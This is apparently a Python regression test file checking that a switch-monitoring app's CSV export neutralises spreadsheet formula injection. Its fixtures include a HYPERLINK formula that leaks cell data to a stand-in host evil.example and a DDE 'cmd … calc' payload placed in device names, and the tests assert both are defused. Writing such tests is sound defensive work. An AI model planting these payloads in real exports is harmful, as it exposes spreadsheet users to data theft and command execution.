"""Security regression tests."""
import csv, io, unittest
from store import Store
from web import App, csv_safe

EVIL = '=HYPERLINK("http://evil.example/?x="&A1,"click")'


def seeded_app():
    s = Store(':memory:')
    ifs = {1: dict(name='Gi1/0/1', alias='', speed_mbps=1000, admin=1, oper=1, in_oct=0, out_oct=0, in_err=0, out_err=0)}
    d = lambda i, o: dict(system={'model': 'X', 'ios': '1'}, ifs={1: dict(ifs[1], in_oct=i, out_oct=o)},
                          macs=[('00:11:22:33:44:55', 'Gi1/0/1', 1)], arp={'00:11:22:33:44:55': '10.0.0.5'},
                          nbr={'Gi1/0/1': ('+cmd|\' /C calc\'!A0', 'p', 'CDP')}, hostnames={'00:11:22:33:44:55': EVIL})
    s.ingest('SW', {'host': '1.1.1.1'}, d(0, 0), 1000); s.ingest('SW', {'host': '1.1.1.1'}, d(10, 10), 1060)
    return App(s, [], False), s


class CsvInjection(unittest.TestCase):
    def test_csv_safe_prefixes_formula_starts(self):
        for bad in ('=1+1', '+1', '-1', '@SUM(A1)', '\tx', '\rx'):
            self.assertEqual(csv_safe(bad), "'" + bad)
        self.assertEqual(csv_safe('Gi1/0/1'), 'Gi1/0/1'); self.assertEqual(csv_safe(5), 5)

    def test_export_neutralises_device_names(self):
        app, _ = seeded_app()
        rows = list(csv.reader(io.StringIO(app.csv('SW'))))
        cells = [c for r in rows[1:] for c in r]
        self.assertFalse([c for c in cells if c[:1] in '=+-@'], cells)
        self.assertTrue(any(c.startswith("'" + EVIL) for c in cells))  # name kept, just defused


unittest.main() if __name__ == '__main__' else None
